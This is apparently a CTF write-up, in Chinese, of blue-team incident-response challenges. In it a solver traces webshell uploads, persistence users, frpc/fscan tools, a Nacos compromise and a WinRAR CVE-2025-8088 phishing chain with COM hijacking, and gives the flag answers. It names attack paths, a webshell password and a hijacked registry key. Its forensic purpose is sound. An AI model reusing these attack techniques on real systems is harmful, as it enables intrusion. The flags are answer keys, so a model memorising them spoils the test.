```

修改 flag 文件权限，在组里面添加 Lab 用户

![](./images/12.webp)

```dust
flag{af8dbd72dfae83f5563a7f8b8e77151c}
```

# 仿真DMZ环境应急响应

## 任务1

```sqf
任务名称：排查漏洞
任务分数：80.00
任务类型：静态Flag
根据开放服务排查审计日志，提交攻击者利用漏洞传入webshell的url，提交示例：flag{/flag/abc/kk=abc}
```

根据下面的木马目录名字 20251224 查看 u_ex251224.log 日志，后面一直在上 aspx 的马，那么 url 就是这个

![](./images/13.webp)

```awk
flag{/plugins/Ueditor/net/controller.ashx action=catchimage}
```

## 任务2

```sqf
任务名称：Windows defender专项
任务分数：80.00
任务类型：静态Flag
提交Windows defender病毒和威胁防护中，拦截攻击者最早执行的命令，提交示例：flag{dir}
```

看 Defender 记录，最早的一个

![](https://img.dkdun.cn/v1/2025/12/46c5f3098eec7125.png)

```bash
flag{whoami}
```

## 任务3

```dust
任务名称：Windows defender专项
任务分数：80.00
任务类型：静态Flag
提交Windows defender病毒和威胁防护中，杀软隔离的第一个webshell文件，提交文件名，提交示例：flag{shell.php}
```

![](./images/14.webp)

```apache
flag{6390217215502412559088650.aspx}
```

## 任务4

```dust
任务名称：日志专项

任务分数：80.00

任务类型：静态Flag

审计web日志，攻击者在多次上传webshell后，最终远控使用的webshell文件是哪个，提交文件名，提交示例：flag{shell.php}
```

根据加载 webshell 的位置找到其他的

![](https://img.dkdun.cn/v1/2025/12/c1e7625450ae5b80.png)

```apache
flag{6390217325293187938071651.aspx}
```

## 任务5

```sas
任务名称：木马专项
任务分数：80.00
任务类型：静态Flag
提交攻击者最终使用的webshell中key和pass，提交示例：flag{key&pass}
```

![](./images/15.webp)

webshell 的 key 是 md5 加密的，解密后字符为 key

```sas
flag{key&solar}
```

## 任务6

```sqf
任务名称：远控专项
任务分数：80.00
任务类型：静态Flag
审计系统日志，提交攻击者远控后关闭Windows defender的时间，可使用桌面\工具\FullEventLogView辅助审计，提交示例：flag{2025/1/1 12:01:01}
```

直接查找 Windows Defender 就能找到

![](./images/16.webp)

```apache
flag{2025/12/24 12:24:07}
```

## 任务7

```dns
任务名称：远控专项
任务分数：80.00
任务类型：静态Flag
审计系统日志，提交攻击者创建的用户名及远程登录IP及时间，提交示例：flag{user&1.1.1.1&2025/1/1 12:01:01}
```

4720 创建用户

![](https://img.dkdun.cn/v1/2025/12/93881d270ebcb61b.png)

开始想的远程就是 rdp 然后一直找的 rdp，一直不对，后面往前翻才发现还有网络登录

![](https://img.dkdun.cn/v1/2025/12/29a81f71f6ac555d.png)

```apache
flag{$system&192.168.70.3&2025/12/24 13:32:13}
```

## 任务8

```sqf
任务名称：恶意文件排查
任务分数：80.00
任务类型：静态Flag
攻击者为了进行内网渗透，上传了内网扫描及其它恶意文件，提交文件的所在路径，提交示例：flag{C:\Windows\System32}
```

在 Administrator 用户下载目录下找到了 frpc 和 fscan 两个工具，一个内网代理转发工具一个扫描工具

![](./images/17.webp)

```css
flag{C:\Users\Administrator\Downloads}
```

## 任务9

```sqf
任务名称：安全加固
任务分数：100.00
任务类型：静态Flag
清除攻击者用于权限维持添加的用户，清除完毕后前往C:\Users\Administrator\Desktop\flag\1.txt读取flag
```

![](https://img.dkdun.cn/v1/2025/12/ef8813ab0ea41412.png)

```dns
flag{d47cab4549e08c5227d2afd5d4e1a051}
```

## 任务10

```sqf
任务名称：安全加固
任务分数：100.00
任务类型：静态Flag
清除攻击者上传的所有webshell，清除完毕后前往C:\Users\Administrator\Desktop\flag\2.txt读取flag
```

删除所有 webshell

![](./images/18.webp)

```llvm
flag{31527b4001257a29c68c357a15376e59}
```

## 任务11

```sqf
任务名称：安全加固
任务分数：100.00
任务类型：静态Flag
清除攻击者上传的所有恶意文件，清除完毕后前往C:\Users\Administrator\Desktop\flag\3.txt读取flag
```

把那两个工具删了就可以了

```apache
flag{42a996202210e8572eebae2968f393db}
```

## 任务12

```scss
任务名称：内网渗透排查
任务分数：80.00
任务类型：静态Flag
开始排查Ubuntu(DMZ2)环境，通过前面排查的内网扫描结果以及攻击者上传的工具，攻击者对于内网机器Ubuntu(DMZ2)进行了漏洞利用，根据相关线索本地访问相关端口，攻击者为了权限维持，后期进行获取更多信息，提交攻击者在web端新增的账号，提交示例：flag{user}
```

查看开放端口，有一个 8848 端口，nacos 服务默认端口

![](./images/19.png)

访问 nacos 服务登录后发现存在另一个 system 用户

```clean
flag{system}
```

## 任务13

```sqf
任务名称：内网渗透排查

任务分数：80.00

任务类型：静态Flag

攻击者在web端获取到了敏感信息后获取到了终端权限，写入了隐藏用户，提交其用户名，提交示例：flag{user}
```

用 lastlog 查找登陆过的用户

![](./images/20.png)

```dust
flag{sys-update}
```

## 任务14

```sqf
任务名称：安全加固

任务分数：100.00

任务类型：静态Flag

清除攻击者在web端新增的用户名后，前往/var/flag/1文件中读取flag并提交
```

```dust
flag{ad31ea22e324ee6effd454decf7477c9}
```

## 任务15

```sqf
任务名称：安全加固

任务分数：100.00

任务类型：静态Flag

清除攻击者在服务器新增的用户名所有信息，前往/var/flag/2文件中读取flag并提交
```

把 /var/tmp/.sys 目录和 /etc/passwd，/etc/shadow 中关于 sys-update 的都删完

![](https://img.dkdun.cn/v1/2025/12/85593bd4695f7dd0.png)

![](https://img.dkdun.cn/v1/2025/12/2f7f6168c68b7fcf.png)

```apache
flag{85fdb55f08925b3ae7149e869124f2c4}
```

## 任务16

```sqf
任务名称：安全加固

任务分数：100.00

任务类型：静态Flag

当前web端存在漏洞，先停止此web服务进程后，前往/var/flag/3文件中读取flag并提交
```

kill web 服务

![](https://img.dkdun.cn/v1/2025/12/b9c125617f75d7fc.png)

```apache
flag{163e32607debcc6091e993929afe8064}
```

## 任务17

```sqf
任务名称：安全加固

任务分数：100.00

任务类型：静态Flag

攻击者通过web漏洞拿到了root账号密码，请修改密码后，前往/var/flag/4文件中读取flag并提交
```

passwd root

```apache
flag{2d1848c8560becac27d30a5d4daf6da3}
```

# 应急溯源

## 任务1

```sqf
任务名称：钓鱼链接地址

任务分数：100.00

任务类型：静态Flag

确认恶意网页地址。
```

看 edge 历史浏览记录

```roboconf
flag{http://www.goog1e.com.cn}
```

## 任务2

```sqf
任务名称：漏洞识别

任务分数：100.00

任务类型：静态Flag

确认该事件中被利用的漏洞编号（CVE） 格式flag{CVE-xxxx-xxxx}
```

[High-severity WinRAR 0-day exploited for weeks by 2 groups - Ars Technica](https://arstechnica.com/security/2025/08/high-severity-winrar-0-day-exploited-for-weeks-by-2-groups/) winrar 的相关漏洞

```apache
flag{CVE-2025-8088}
```

## 任务3

```gml
任务名称：应用版本

任务分数：100.00

任务类型：静态Flag

确定存在漏洞的应用版本，flag{x.xx.x}
```

查看 WinRAR 的版本

```apache
flag{7.12.0}
```

## 任务4

```sqf
任务名称：触发点
任务分数：100.00
任务类型：静态Flag
定位钓鱼文件（以主机证据为准，提交无后缀文件名）。flag格式：flag{钓鱼恶意文件名}
```

看下载的文件

![](https://img.dkdun.cn/v1/2025/12/a0457ebe40d593ba.png)

```dust
flag{GoogleUpdate}
```

## 任务5

```sqf
任务名称：劫持手法与位置
任务分数：200.00
任务类型：静态Flag
确定本事件使用的劫持/加载手法类型，并提交“被劫持的位置”（注册表键路径)，flag格式：flag{HKCU\xxxxx}
```

根据这个 CVE 会加载 dll 文件排查

![](https://img.dkdun.cn/v1/2025/12/e15a2e73a6a0dcfe.png)

```apache
flag{HKCU\SOFTWARE\Classes\CLSID\{1299CF18-C4F5-4B6A-BB0F-2299F0398E27}\InprocServer32}
```

## 任务6

```sqf
任务名称：二阶段落地文件
任务分数：100.00
任务类型：静态Flag
确定二阶段落地文件最终路径（精确到文件名）。flag格式：flag{落地文件完整路径}
```

加载的 dll，路径在注册表里可以看到

```moonscript
flag{C:\Users\setadmin\AppData\Local\Microsoft\Edge\User Data\msedge.dll}
```

## 任务7

```sqf
任务名称：任务7
任务分数：100.00
任务类型：静态Flag
确认该事件使用的回连通信类型（只写一个词）。flag类型：flag{c2_type}
```

```dust
flag{http}
```

## 任务8

```sqf
任务名称：远控木马回连目的地
任务分数：100.00
任务类型：静态Flag
确定回连目的地（IP:Port），flag格式为：flag{ip:port}
```

丢到沙箱看网络行为

![](https://img.dkdun.cn/v1/2025/12/d026957ba1d59629.png)

直接在机器里运行一下 dll 文件，然后用 netstat -an 也可以看到外联的，但是过会儿就看不见了

```apache
flag{192.168.0.144:82}
```
